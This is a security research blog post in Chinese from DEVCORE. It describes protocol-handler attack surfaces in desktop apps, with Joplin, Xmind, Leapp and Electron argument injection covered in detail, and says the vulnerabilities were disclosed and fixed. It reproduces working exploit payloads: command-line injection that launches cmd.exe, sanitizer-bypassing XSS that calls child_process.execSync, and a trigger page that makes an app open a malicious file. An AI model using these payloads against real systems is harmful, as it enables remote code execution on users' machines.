---
title: BLOG
source: https://devco.re/blog/2026/12/16/protocol-handler-attack-surface-one-idea-10-plus-rces/
source_host: devco.re
clip_date: 2026-12-16T20:00:55+08:00
trace_id: fe85f787-a86e-4e6c-b4ec-70d62672ec0d
content_hash: e1d02a1602b96b21215422a6f70f81dc0c98346adae065ed106bd844d59de271
status: synced
tags:
  - 协议分析
  - Windows逆向
series: null
feed_source: DEVCORE
ai_summary: Protocol Handler 是一條被忽略的攻擊面：在已安裝對應軟體的主機上，使用者只要在惡意網頁點擊「開啟」，攻擊者就能遠端執行任意程式碼；同一思路在 10+ 款軟體中皆成立。
ai_summary_style: key-points
images_status:
  total: 21
  succeeded: 21
  failed_urls: []
notion_page_id: 43875244-d011-8180-b9b6-fc24411ea1fa
ioc:
  cves:
    - CVE-2018-1000006
    - CVE-2022-30190
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> Protocol Handler 是一條被忽略的攻擊面：在已安裝對應軟體的主機上，使用者只要在惡意網頁點擊「開啟」，攻擊者就能遠端執行任意程式碼；同一思路在 10+ 款軟體中皆成立。
> 
> - **瀏覽器緩解與繞過：** 現代瀏覽器會先對傳給外部處理程序的 URL 做百分號編碼，讓 `"` 參數注入失效；但 Windows 的 `/xxx` 參數風格與 Win+R 直接輸入仍可繞過，Electron 另有 CVE-2018-1000006 黑名單阻擋 `--` 類旗標。
> - **Electron 的三個關鍵開關：** `nodeIntegration` 開啟時 XSS 直接等於 RCE；`sandbox` 開啟會使 `nodeIntegration` 失效；`contextIsolation` 則隔離 preload 與頁面共用內建物件，阻斷原型鏈污染。
> - **經典案例：** Joplin 的 `newNote` 可寫入筆記，繞過 sanitizer 的 mutation XSS；Logseq 靠 Electron 對 `file://` 一律視為同源，加上 UNC Samba 載入可控頁面，再以 `runCli` 指令注入；Obsidian 利用 MathJax `\href` 與 `app://local/`；Xmind 逆向 bytecode 後以備記的 mutation XSS 觸發。
> - **非 Electron 手法：** Paint.NET 以 `/setenv:SystemRoot=\\IP\share` 讓程式從遠端載入 DLL；OneMore 透過 reflection 觸發 `RunPluginCommand`，載入 UNC 上的 plugin JSON；Livebook 因 pattern matching 漏判，URL 被交給 `cmd /c start` 而觸發路徑穿越。
> - **方法論：** 以 `second-instance`／`open-url` 字串追蹤入口、用 `--remote-debugging-port` 與 `--inspect` 除錯、以 `npx asar extract` 解包、靠 Process Monitor 抓啟動參數，再從 `ipcMain`／DevTools 斷點找可利用指令。

[技術專欄](https://devco.re/blog/category/%E6%8A%80%E8%A1%93%E5%B0%88%E6%AC%84) [#Protocol Handler](https://devco.re/blog/tag/Protocol%20Handler/) [#Electron](https://devco.re/blog/tag/Electron/) [#RCE](https://devco.re/blog/tag/RCE/) [#XSS](https://devco.re/blog/tag/XSS/) [#Vulnerability](https://devco.re/blog/tag/Vulnerability/) [#Windows](https://devco.re/blog/tag/Windows/)

## Protocol Handler 攻擊面：一個想法，10+ 個 RCE

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/133a4fac5bf70db8.png)

* * *

**註**：本文介紹的 protocol handler 漏洞，皆由 [maple](https://x.com/maple3142) 於 2023 年第三屆 [實習生計畫](https://devco.re/blog/2026/12/15/11th-internship-program-recruit/) 期間發現，現經整理後公開。文中測試皆基於當時版本，相關漏洞均已依揭露流程回報廠商並已修復。

## AI 時代，想法決定成果

這一年 AI 輔助挖掘漏洞的能力進步極快，許多時候只要切入點正確、給出明確的 prompt，就能迅速找到漏洞。然而，當多數研究者使用相近的模型、關注相同的目標時，撞洞自然成為常態。我們今年初準備 [Pwn2Own Berlin 2026](https://devco.re/blog/2026/12/09/pwn2own-berlin-2026-how-did-we-hack-webkit-with-and-without-codex/) 時便遇到這個情況：透過 AI 找到的第一個 Safari 漏洞，事後確認不僅早已修補，也與其他研究員獨立發現的漏洞重疊。

在 AI 大幅降低分析門檻、撞洞頻率越來越高的時代， **擁有獨立的研究思路、能鎖定具潛力的攻擊面，才是真正拉開差距的關鍵**。確立方向後，過去需要耗費大量時間翻閱原始碼、反覆驗證的繁瑣流程，都能交由 AI 加速處理，進而放大研究成果。

這與 Angelboy 的 [Streaming vulnerabilities from Windows Kernel](https://devco.re/blog/2024/08/23/streaming-vulnerabilities-from-windows-kernel-proxying-to-kernel-part1/) 系列如出一轍：從既有的 MSKSSRV 漏洞出發，切入長期受忽略的 Kernel Streaming 攻擊面，兩個月內便找出超過 10 個漏洞，並在 Pwn2Own Vancouver 2024 成功攻下 Windows 11；後續沿著同一條研究主軸深入挖掘，更在 Kernel Streaming 上 [累計發現超過 20 個漏洞](https://devco.re/blog/2024/10/05/streaming-vulnerabilities-from-windows-kernel-proxying-to-kernel-part2/) 。

另一項代表案例，則是我們第三屆的實習生 [maple](https://x.com/maple3142) （現已加入 DEVCORE 團隊）。2023 年 maple 在實習期間尋找研究題目時，我們建議他切入桌面應用程式註冊的 URL protocol handler：也就是使用者在網頁點擊 `xxx://` 連結時，系統藉以呼叫本機應用程式的機制。這類攻擊面既少見於傳統教材，公開討論也相對稀少，突破空間相當大；加上現今許多桌面軟體採用 Electron 開發，深入分析後往往會回到 JavaScript 層面的安全問題，正好發揮 maple 在 JS 領域的專長。最終，他在 [Joplin](#joplin) 、 [Obsidian](#obsidian) 、 [Xmind](#xmind) 、 [Logseq](#logseq) 、 [Paint.NET](#paintnet) 等十餘款知名軟體中成功挖掘出 RCE（完整清單見下方總覽表）。

這些漏洞的觸發流程相當直覺：只要目標主機安裝了對應軟體，使用者瀏覽惡意網頁，並在瀏覽器提示是否開啟應用程式時點擊「開啟」，攻擊者即可在受害主機上執行任意程式碼（部分案例需搭配額外前置條件，細節請見下方筆記）。實習期間的每週例會，maple 幾乎都能回報一至兩個新的 RCE。在 AI 輔助成為日常的今日，這樣的節奏或許看似平常，但在沒有 AI 工具、且每週僅實習兩天的 2023 年，這速度堪比 AI XD

整段實習期間，maple 累計發現 10+ 個 RCE，其中部分案例受限於廠商的漏洞揭露政策，無法逐一列出或公開技術細節（例如知名產品 [Notion](https://hackerone.com/notion?type=team#user-content-disclosure-policy) 等）。

我們一直認為 maple 這項研究極具代表性，尤其在這個 AI 時代更值得借鏡，因此特別釋出當時的研究筆記，除了供有興趣的工程師與研究員參考，也希望能讓學生們一窺 DEVCORE 實習生實際投入的研究內容。順帶一提， [DEVCORE 2027 第十一屆實習生計畫](https://devco.re/blog/2026/12/15/11th-internship-program-recruit/) 目前正開放報名，截止時間為 2027/01/10 23:59。本屆同樣設有「紅隊未知技能研究與開發」方向，若你對真實產品的漏洞研究與新型態攻擊手法有興趣，歡迎踴躍申請。

## maple 的期末筆記：Protocol Handler 攻擊面

以下保留了 maple 2023 年實習期末筆記的原貌，並補上案例總覽。表中所有案例皆以「目標主機已安裝對應軟體，且使用者於瀏覽器提示點擊『開啟』」為前提，僅列出額外所需的觸發條件：

| 軟體  | 類型  | 手法  | 額外條件 |
| --- | --- | --- | --- |
| [Leapp](#leapp) | Electron | `leapp://` 會直接從 npm 安裝 plugin，發布一個惡意 plugin 就能 RCE | 無   |
| [Joplin](#joplin) | Electron | 用 `newNote` 寫入筆記，繞過 sanitizer 的 XSS 加上 `nodeIntegration` 就是 RCE | 無   |
| [Xmind](#xmind) | Electron | 用 `open-url` 開啟遠端的 xmind 檔，備記裡的 mutation XSS 變成 RCE | 要點開節點的備記 |
| [Cider](#cider) | Electron | handler 有 code injection，再透過 IPC 安裝 plugin | Cider 要已經開著 |
| [Obsidian](#obsidian) | Electron | 用 `new` 寫入筆記，MathJax 的 `\href` 造成 XSS 再到 RCE；另外還有任意讀檔 | 要點擊筆記裡的連結 |
| [Logseq](#logseq) | Electron | 用 `quickCapture` 插入 iframe，經 UNC 載入 `file://` 頁面，再呼叫 `runCli` 指令注入 | Windows、有裝 git、連得到外部的 Samba |
| [Paint.NET](#paintnet) | .NET | 注入 `/setenv` 改掉 `SystemRoot` ，經 UNC 載入遠端 DLL | 連得到外部的 Samba |
| [OneMore](#onemore) | .NET | 呼叫 `RunPluginCommand` ，經 UNC 載入遠端的 plugin 設定 | 連得到外部的 Samba |
| [Livebook](#livebook) | Elixir | `livebook:` 被交給 `cmd /c start` ，利用它優先找檔案的特性，執行自動下載的檔案 | Windows、Chrome 自動下載 |

### 背景

#### Protocol Handler 是什麼

桌面應用程式可以註冊一些特殊的 protocol 例如 `Discord:`，那麼在瀏覽器中點擊 `Discord://foobar` 這樣的連結時瀏覽器就會詢問是否要打開 Discord。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/abbb3ef219d185b8.png)

在 Windows 下，protocol handler 的註冊是寫在註冊表 (Registry) 中的，例如以 `Discord:` 來說它會出現在 `HKEY_CLASSES_ROOT\Discord\shell\open\command` 底下:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ff4abf5f90307e11.png)

當 Windows 開啟 `Discord://foobar` 時所做的事就是去查註冊表，然後把裡面的 `%1` 換成 `Discord://foobar` 再執行之:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/59992ccba0052836.png)

要方便查詢一個系統上有哪些 URL Protocol Handler 的話可以用 [URLProtocolView](https://www.nirsoft.net/utils/url_protocol_view.html) 這個工具來做到。

Windows 10 上 UWP 應用程式的 protocol handler 註冊方法有點不同，要到 `HKEY_CLASSES_ROOT\Extensions\ContractId\Windows.Protocol\PackageId` 底下找到展開指定 package name 的機碼，然後底下找 `CustomProperties` 就能看到對應的 protocol handler 名稱了。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/30e58b79ca9830a8.png)

#### 先前的研究，與瀏覽器後來的改進

在 2021 時就有一篇文章 [Attack Surface Analysis - Part 2 - Custom Protocol Handlers](https://parsiya.net/blog/2021-03-17-attack-surface-analysis-part-2-custom-protocol-handlers/) 就是專門為了這種 protocol handler 的攻擊面而寫的，不過兩年過去後瀏覽器也有不少變化導致某些攻擊手法不再適用。

其中一個很常用的攻擊手法是利用 protocol handler 中的 `%1` 其實只是個 substitution 的性質，所以若是 url 中有包含雙引號的話是可以達成 argument injection 的。

例如下面這個就是利用 `"` 字元去達成 argument injection，然後透過 Electron (Chromium) 的參數去達成指令執行的效果:

```html
<iframe src='msteams://?"
  --disable-gpu-sandbox
  --no-sandbox
  --gpu-launcher="cmd.exe /c start calc | pause
'>
</iframe>
```

然而現在的瀏覽器已經會在呼叫 protocol handler 前要先把 url encode 過，所以現在透過瀏覽器開啟 `foo://" --bar` 的話相當於執行 `foo.exe "foo://%22%20--bar/"` 而已。這個在 Chromium 中是在 [Issue 785809: Security: Chrome does not percent-escape the URL passed to external handler](https://bugs.chromium.org/p/chromium/issues/detail?id=785809) 加上去的。

不過現在在 Windows 下還是可在 Win+R 出現的執行視窗中輸入 protocol url，而在這邊輸入的 url 是不會被 url encode 的，所以理論上對於大部分使用 Electron 的應用程式來說應該還是能從這邊觸發才對，但實際上測試卻做不到:

```
notion://" --disable-gpu-sandbox --no-sandbox --gpu-launcher="cmd.exe /c start calc | pause
```

查點資料後能發現有 [Protocol Handler Vulnerability Fix](https://www.electronjs.org/blog/protocol-handler-fix) (CVE-2018-1000006) 這個官方公告，到 GitHub 上能找到對應的 [commit](https://github.com/electron/electron/commit/a250089a40f76726cf5980a1f454e600037835aa) ，能知道說這邊 Electron 也有特別針對這類攻擊有特別修復:

```cpp
bool CheckCommandLineArguments(int argc, base::CommandLine::CharType** argv) {
  const base::CommandLine::StringType dashdash(2, '-');
  bool block_blacklisted_args = false;
  for (int i = 0; i < argc; ++i) {
    if (argv[i] == dashdash)
      break;
    if (block_blacklisted_args) {
      if (IsBlacklistedArg(argv[i]))
        return false;
    } else if (IsUrlArg(argv[i])) {
      block_blacklisted_args = true;
    }
  }
  return true;
}
```

簡單來說就是如果 url 參數已經出現過了，那麼就會對後面的參數檢查是否在黑名單中，是的話就直接退出。

而現在在新版的 Electron 還更加激進，只要有個長的像 url 的參數那麼它後面就不能接任何其它參數 ([PR](https://github.com/electron/electron/pull/13039))，例如 `myelectronapp.exe "hello:" "world"` 是會直接退出的。

#### 不只網址：從 docx 觸發

另外是 protocol handler 的觸發點其實也不只有網址，還有在 Word 中打開一份未知的 docx 文件也是有可能觸發。例如先前有個叫 [Follina](https://blog.qualys.com/product-tech/2022/06/14/detect-the-follina-msdt-vulnerability-cve-2022-30190-with-qualys-multi-vector-edr-context-xdr) 的漏洞其實也是 protocol handler 相關漏洞的一種，主要是攻擊 `ms-msdt://` 這個 protocol handler。

`ms-msdt://` 是怎麼觸發漏洞的並不是重點，而是它利用 docx 的去觸發 protocol handler 的機制可以讓這有更廣的攻擊面。

參考現有的 [POC](https://github.com/JohnHammond/msdt-follina) 可知它的原理是透過在 docx 嵌入一個 OLE Object，目標指向一個外部的 HTML，而外部 HTML 中包含了一段 JavaScript:

```javascript
location.href = 'ms-msdt://...'
```

此時只要用 Word 開啟生成出的惡意 docx 就會 **直接觸發** protocol handler，和瀏覽器不同的點是它不會有詢問是否要開啟的 popup，因此也會有更廣的攻擊面。

不過實際上操作時會遇到所謂的 **受保護的檢視**，所以在一般情況下可能並沒比直接在瀏覽器中觸發好太多。不過有多的一個好處是可以隱藏要開啟的目標應用程式名稱。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/930c252d175d6a72.png)

例如這個是從 Chrome 開啟 `ms-msdt://` 時的警告，看起來自然是比較可疑了一點:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/46b28acf0aacbb3f.png)

#### Electron 架構

Electron 在後面的範例中佔了不小的比例，而要能有效的對 Electron 應用程式進行攻擊也是需要對 Electron 的架構有一些了解才行。

Electron 主要分成 main process 和 renderer process，透過 IPC 的溝通來達成互動:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/44f08410ce7e19ec.png)

main process 是在 V8 引擎上執行的 node.js，而 renderer process 是 Chromium，裡面處理所有 HTML/CSS 和 client-side JS 的操作。

在 Electron 中 main process 在新增 renderer 的時候可以決定要不要開放 node.js API 給 renderer process (`BrowserWindow`)，這個功能叫做 `nodeIntegration` 。開啟狀態下時 renderer process 就能透過 `require` 操作任何的 node.js modules，所以也就有自由在 host 執行程式碼的權限。

當 `nodeIntegration` 關閉時 renderer process 的表現就比較像一般的瀏覽器一樣，沒有 OS 的 api 可以呼叫。不過為了要和 main process 溝通，勢必要有方法能 expose IPC bridge 給 client-side JS。為了解決這個問題就有了 `preload` 的功能。

`preload` 和 `nodeIntegration` 一樣是一個選項，它的值是一個 JS file path，每次當 renderer 載入新頁面時 Electron 會在 renderer 中的一個隔離出來的環境下執行 `preload` 。 `preload` 在預設情況下 (`sandbox: true`) 擁有一個被閹割過的 `require` ，可以存取部分的 node.js 和 electron modules，也能 expose 一些物件或是 api 給 client-side JS，其中也包括 IPC bridge 的部分。

不過在舊版 Electron 的實作中 preload script 跑的那個 **隔離出來的環境** 其實沒有想像中的隔離，實際上它還是和 client-side JS 部分是共用 `Object`, `Function` 等基本物件的。這就有了個問題，就是 client-side 可以透過修改一些內建物件的行為(例如 `Function.prototype.call = function() { ... }`) 去影響 preload script 的執行。這就導致 client-side 有可能拿到原本只有 preload script 才能碰的高權限 api (e.g. `require`)。

為了解決這個問題 `contextIsolation` 就出現了，啟用時它會把 preload 跑在另一個完全隔離的環境 (但還是在 renderer process 中)，此時修改內建物件的行為就不再會影響 preload script 了。

### Electron 應用程式

#### Leapp

這邊會透過 [leapp](https://github.com/Noovolari/leapp) 介紹一個簡單的例子，它具體來說不是個 bug 而是個 feature，但實際上卻能造成一些安全上的問題。

leapp 是個基於 Electron 寫的一個桌面應用程式，主要功能是用來管理 AWS, Azure 等雲端平台的一些認證資訊方面的操作。在它的官網可以找到 [Plugins](https://www.leapp.cloud/plugins) 頁面，點擊頁面上的 Install 按鈕時瀏覽器會詢問是否要開啟 leapp:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d940609ca16448be.png)

一旦按下開啟就會打開 leapp，而 leapp 此時就會自動安裝選定的 plugin 到電腦上。在原本 Plugins 的頁面上把滑鼠放到 Install 上也能看到它的連結目標是個 `leapp://...` 格式的 url:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/824d50152b198ff3.png)

在 Windows 下這個是透過去 registry 中 `HKEY_CLASSES_ROOT\leapp\shell\open\command` 底下找到要啟動的目標，然後把其中的 `%1` 換為 `leapp://...` 的 url 之後去啟動目標 exe。而 Electron 中在 Windows 底下根據 [官方文件](https://www.electronjs.org/docs/latest/tutorial/launch-app-from-url-in-another-app#windows-code) 會觸發的是 `second-instance` event，而目標的 url 就在 `commandLine` 之中。

在 leapp 的 GitHub 上也能找到對應的 [handler](https://github.com/Noovolari/leapp/blob/568fef793238733f1e11742622632ccf997aaa9e/packages/desktop-app/electron/main.ts#L285-L308) ，可知它在接收到 url 之後會把 `leapp://` 的開頭去掉，然後透過 `PLUGIN_URL` event 送到 renderer 去處理:

```javascript
win.webContents.send("PLUGIN_URL", argv[argv.length-1]?.split("leapp://")[1]);
```

所以只要搜尋 `PLUGIN_URL` 就能找到 renderer 中的 [handler](https://github.com/Noovolari/leapp/blob/568fef793238733f1e11742622632ccf997aaa9e/packages/desktop-app/src/app/app.component.ts#L285-L287):

```javascript
ipc.on("PLUGIN_URL", (_, url) => {
    this.pluginManagerService.installPlugin(url);
});
```

可見它會把 url 傳到 [`installPlugin`](https://github.com/Noovolari/leapp/blob/568fef793238733f1e11742622632ccf997aaa9e/packages/core/src/plugin-sdk/plugin-manager-service.ts#L157) 中:

```javascript
async installPlugin(url: string): Promise<void> {
    const packageName = url.replace("leapp://", "");
    const pluginsDir = this.nativeService.os.homedir() + "/.Leapp/plugins";

    this.logService.log(new LoggedEntry(`We are ready to install Plugin ${packageName}, please wait...`, this, LogLevel.info, true));

    const npmMetadata = await this.http.get(`https://registry.npmjs.org/${packageName}`, { responseType: "json" }).toPromise();
    if (!npmMetadata["keywords"] || !npmMetadata["keywords"].includes("leapp-plugin")) {
        throw new LoggedException(`${npmMetadata["name"]} is not a Leapp plugin`, this, LogLevel.error, true);
    }
    const version = npmMetadata["dist-tags"].latest;
    const tarballUrl = npmMetadata.versions[version].dist.tarball;
    const tarballPathComponents = tarballUrl.split("/");
    const tarballFileName = tarballPathComponents[tarballPathComponents.length - 1];
    const tarballBuffer = await this.http.get(tarballUrl, { responseType: "arraybuffer" }).toPromise();
    const tarballFilePath = this.nativeService.path.join(pluginsDir, tarballFileName);
    this.nativeService.fs.writeFileSync(tarballFilePath, Buffer.from(tarballBuffer));

    const pluginDir = this.nativeService.path.join(pluginsDir, packageName);
    await this.nativeService.fs.remove(pluginDir);
    await this.nativeService.fs.ensureDir(pluginDir);

    await this.nativeService.tar.x({
        file: tarballFilePath,
        strip: 1,
        ["C"]: pluginDir,
    });

    await this.nativeService.fs.remove(tarballFilePath);
    this.logService.log(new LoggedEntry(`Plugin ${packageName} installed correctly.`, this, LogLevel.info, true));
}
```

這邊可看出它會對傳入的 `packageName` 去 npmjs 找尋是否有對應的 package，並檢查 keywords 中是否有 `leapp-plugin` 。是的話就從 npm 上下載 tarball 並解壓縮到 plugin 資料中。另外在同個檔案還能看到它有 loadPlugin 部分的程式碼，裡面雖然看似是有在載入 plugin 前對 plugin 做些驗證，但實際上這個功能卻是 [關閉](https://github.com/Noovolari/leapp/blob/568fef793238733f1e11742622632ccf997aaa9e/packages/core/src/models/constants.ts#L60) 的狀況。

因此惡意的攻擊者可以參考 [官方教學](https://github.com/Noovolari/leapp-plugin-template) 在 npm 上上傳 plugin，然後只要在網頁中嵌入 `leapp://my-malicious-plugin` 之類的網址，然後只要有人安裝了 leapp 並點了連結就會觸發了。

#### Joplin

這邊會介紹一個可以經由 protocol handler 觸發的 XSS，而達成 RCE 的案例，目標是 [Joplin](https://joplinapp.org/) ，一個基於 Electron 的筆記軟體。

參考官方文件 [External URL links](https://joplinapp.org/external_links/) 可知 Joplin 有支援 `joplin://x-callback-url/openNote?id=<note id>` 等其他幾個相同格式的 deep link。

至於要找尋它真正是怎麼 handle url 的方法和技巧也不難，以 Electron 來說就是尋找 `second-instance` 或是 `open-url` (MacOS 下的 url protocol handler) 等的字串，然後一層一層追下去就行了。以 Joplin 來說不管是哪個都會找到 [`openCallbackUrl`](https://github.com/laurent22/joplin/blob/9f012583412b98cc13836f7cd6b8e1045e39c995/packages/app-desktop/ElectronAppWrapper.ts#L378-L382) 函數，它會把 url 傳到 renderer 的 `openCallbackUrl` handler 之處。

找到 [MainScreen#openCallbackUrl](https://github.com/laurent22/joplin/blob/9f012583412b98cc13836f7cd6b8e1045e39c995/packages/app-desktop/gui/MainScreen/MainScreen.tsx#L175-L178) 之後可知它會 parse url 把 url `pathname` 中斜線分隔的最後一段當作 `commandName` ，而另外取 query string 中的 `id` 當作 `args` 參數傳入 [CommandService#execute](https://github.com/laurent22/joplin/blob/9f012583412b98cc13836f7cd6b8e1045e39c995/packages/lib/services/CommandService.ts#L241-L249) 中。

這邊會發現 `commandByName` 裡面會查表找 command 是否存在，而要純靠靜態看 code 找出它到底有哪些 command 在上面不是很容易，所以到這邊可以改用動態分析的方式查找。以 Joplin 來說這是很簡單的，只要打開 Joplin 在選單的 Help > Toggle development tools 點一下就會彈出一個 Chromium DevTools 供你 debug。

然後這邊可以開啟 Search 的分頁搜尋比較可能定位到那個函數的關鍵字，例如 `Cannot execute a command without a runtime` 這種錯誤訊息就很適合，之後在要中斷的地方下 breakpoint 後用 Win+R 執行 `joplin://x-callback-url/test?id=1234` 就能觸發中斷點了。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bed0fbdac1112cb1.png)

在視窗的右側可以找到查看變數的地方，而這邊的目標就是那個 command 的表，也就是 `this.commands_` ，展開來就能發現有很多額外的指令可以使用。接下來就是找到感覺可能有機會利用的指令，找到它底下的 `runtime.execute` 函數就能知道它究竟是在做什麼了。

其中有個 `newNote` 的指令所做的事就如它的名字所示的一樣，新增一個 note 而已。不過它是可以額外接受一個參數當作新 note 的內容的，所以 `joplin://x-callback-url/newNote?id=helloworld` 就會新增一個 note 以 `helloworld` 當作 markdown 內容。

看到可以自由插入 markdown 時我的第一想法就是 — 它能不能 XSS? 因為在 DevTools 中的 console 輸入 `require` 會發現 Joplin 是有啟用 `nodeIntegration` 的，也就是說 XSS == RCE。所以我就去研究了它做 [html sanitize](https://github.com/laurent22/joplin/blob/v2.10.18/packages/renderer/htmlUtils.ts#L147) 的方式，然後果真有發現到一個可以繞過它 sanitizer 的 payload:

```html
<div><svg><style></svg><iframe srcdoc="<script>top.require('child_process').execSync('calc')</script>"></iframe></div>
```

> 這邊主要是利用 `style` tag 中的內容按 html 標準解析就算遇到 `<` 等字元都還是能當 plaintext 處理的性質，結合 `svg` tag 是按照類似 XML 較嚴格的方式來解析 markup 來繞過的

所以只要把這個 XSS payload 放到 `joplin://x-callback-url/newNote?id=` 後面，然後一旦透過 protocol handler 新增了 note 就會觸發 XSS，然後執行那段 js 彈出計算機。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1af41f9938499976.gif)

目前這個漏洞已經在 [v2.10.19](https://github.com/laurent22/joplin/releases/tag/v2.10.19) 修復了，相關的 commit 是 [Desktop: Security: Fixed possible XSS injection](https://github.com/laurent22/joplin/commit/b26bc9ed5f16ff9bbd7a8fb8cc4942e461a9827a) 。

#### Xmind

[Xmind](https://xmind.app/) 是一個心智圖軟體，目前的最新版也是一個 Electron 的桌面應用程式，不過是閉源的所以沒辦法直接看到程式碼，而且它也不允許開啟 DevTools 的功能。不過要逆向一個 Electron 寫的應用程式其實也有很多技巧可以利用，例如 Electron 官方就有記載 [Supported Command Line Switches](https://www.electronjs.org/docs/latest/api/command-line-switches) ，裡面很多的 flags 其實在許多的第三方 Electron 應用程式下都是有用的，其中最有用的兩個應該是

-   –remote-debugging-port=port
-   –inspect\[=\[host:\]port\]

前者是能讓你 debug Electron renderer 部分的程式碼的，這部分和在 Electron 中透過 F12, Ctrl-Shift-I 或是選單開啟的 DevTools 是等價的，而後者是可以 debug Electron main process 用的。例如以 debug Xmind 來說可以找到 `Xmind.exe` 的路徑，然後執行:

```powershell
&"C:\path\to\xmind\Xmind.exe" --remote-debugging-port=9222 --inspect=9229
```

此時開啟一個 Chromium 的瀏覽器打開 `chrome://inspect/` 頁面並等一會就能看到類似這樣的畫面:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/49856ed68cce7c0c.png)

上面的四個是 renderer processes，而最下面那個是 Electron main process，點擊 inspect 按鈕就可以 debug 了。不過以 Xmind 來說 要動態 debug main process 其實是很難的，因為在 Console 分頁可以發現有很多從 `evalmachine.<anonymous>:1` log 出來的訊息，點進去什麼 code 都看不到，這是因為它的 main process 跑的其實是 v8 bytecode，所以是沒辦法很簡單的做逆向的。

所以這邊也有個靜態處理的方法，首先是到 Xmind 的安裝資料夾找到一個 `resources` 的資料夾，複製一份出來之後在裡面利用 `npx asar extract app.asar ../app_asar` 可以解壓出一些檔案，其中有個 `main/main.bytecode` 的檔案就是 main process 中跑的程式，但就如前面所說是 v8 bytecode，所以逆向處理不好做。

不過我這邊直接透過 `strings` 在裡面找到了一些有趣的字串:

```swift
POST /custom-url/xmind-zen/editor/open-file
POST /custom-url/xmind-zen/editor/open-url
POST /custom-url/xmind-zen/editor/import-file
POST /custom-url/xmind-zen/preferences
POST /custom-url/xmind-zen/feedback
POST /custom-url/xmind-zen/about
```

從這邊直接猜它和 url protocol `xmind-zen://` 有關，配合 main process log 出來的資訊可以發現它確實有這幾個 url 存在，但還不知道怎麼使用這幾個 url:

-   `xmind-zen://editor/open-file`
-   `xmind-zen://editor/open-url`
-   `xmind-zen://editor/import-file`

這邊有個技巧是可以去官網找找有沒有相關的觸發點存在，例如 Xmind 官方有個 [Mindmap Gallery](https://xmind.app/share/) 可以看到別人做的心智圖，隨便點一個打開可以在右上角的選單找到一個 **Open With App** 文字，點擊之後允許開啟 Xmind 就會發現在網站上顯示的 mindmap 就已經出現在新開啟的視窗中了，且 main process 的 log 還顯示了它開啟的 url 是什麼:

```
xmind-zen://editor/open-url?url=A_S3_URL
```

而那個 S3 的 url 直接瀏覽時會下載一個 xmind 格式的檔案，然後如果把這個地方的 url 改成是自己的一個 server 也能收到 request，這代表這個功能就如預期是個從 url 下載並開啟檔案的功能。

當然，假設今天 main process 沒有 log，有辦法簡單的找到瀏覽器開啟的 url 是什麼嗎? 這邊的一個做法是直接去逆向網頁上的 JS 看究竟是什麼地方觸發的，然後把 url 抓出來。另一個方法是透過一個很厲害的工具 – [Process Monitor](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon) 來做到。這個工具類似 Linux 下的 `strace` 可以觀測到 process 所做的各種操作。

下載完開啟後在 filter 中增加一個 **Operation is Process Start** 的條件讓它不要顯示太多無關緊要的資訊，然後再回到 Xmind 的網頁上點 **Open With App** 就能在裡面看到一個 Process Start 的 event，檢視詳細資訊就能在裡面找到它的啟動參數 (url) 了。

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/932bc65953ac8e20.png)

總之，目前有個可以 **從任何 url 開啟 xmind 檔案** 的 protocol handler 可以利用，所以下一步自然是找找看有沒有方法透過這個檔案格式在 Xmind 中拿到 XSS 之類的，因為這次一樣有啟用 `nodeIntegration` ，所以 XSS = RCE。

經過一些測試發現 Xmind 裡面有個功能是在節點的上面增加 **備記** 的功能，上面還支援一些 html 的 rich text 的功能:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/4f714c310919936a.png)

這邊透過 renderer 的 DevTools 可知它使用的是 [Trix Editor](https://github.com/basecamp/trix) ，一個 rich text editor。裡面看起來是有經過 parse 成 DOM tree 之後再 serialize 回 html 的過程，中途還會過濾許多有機會觸發 XSS 的 tag。不過這種操作就讓我想起了之前的 [Mutation XSS via namespace confusion – DOMPurify < 2.0.17 bypass](https://research.securitum.com/mutation-xss-via-mathml-mutation-dompurify-2-0-17-bypass/) ，它特別說明了在 parse 後又 serialize 回來有可能會造成某些預期外的結果，所以我就拿文章中給的 payload 直接去試，結果真能成功在 Trix Editor 中 XSS。

```html
<form><math><mtext></form><form><mglyph><style></math><img src onerror='alert(`XSS`)'>
```

所以剩下就是想辦法構造出一個包含 XSS payload 的 xmind 檔案了，觀察一下可以發現 xmind 格式其實就是一個包含了些圖片和 json 的 zip，而心智圖主要的內容都在 `content.json` 之中，只要把 **備記** 的對應欄位的內容改成 payload 再重新壓回 zip 就能成了。

之後在 Xmind 中打開那個檔案，點擊中間節點右邊的按鈕(展開備記)就能彈出 calc 了:

![](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0000b15abed86a98.gif)

所以最後只要自己找個 server host 一個 html 和能 RCE 的 xmind 檔案弄類似下方的 HTML 就能做到從 protocol handler 達成 RCE 的目標了:

```html
<button id="trigger">Trigger</button>
<script>
    trigger.onclick = () => {
        const url = `${location.protocol}//${location.host}/exp.xmind`
        location = 'xmind-zen://editor/open-url?url=' + encodeURIComponent(url)
    }
</script>
```

另外我在發現這個的過程中知道 Xmind 有個功能是可以在 Xmind 官網分享心智圖的功能 (也就是前面說到的 Gallery)，這個可以在選單的 **檔案 > 分享** 中找到。對於分享出去的心智圖是能直接在網頁上就能顯示的，不用另外安裝 client 也能看到。

所以很自然的想法就是這個 XSS 上傳之後還能不能 XSS? 而結果自然是可以，而且它還不用像前面使用複雜的 mutation XSS，直接用最簡單的 `<img src=x: onerror=alert(document.domain)>` 就能彈 alert 了。

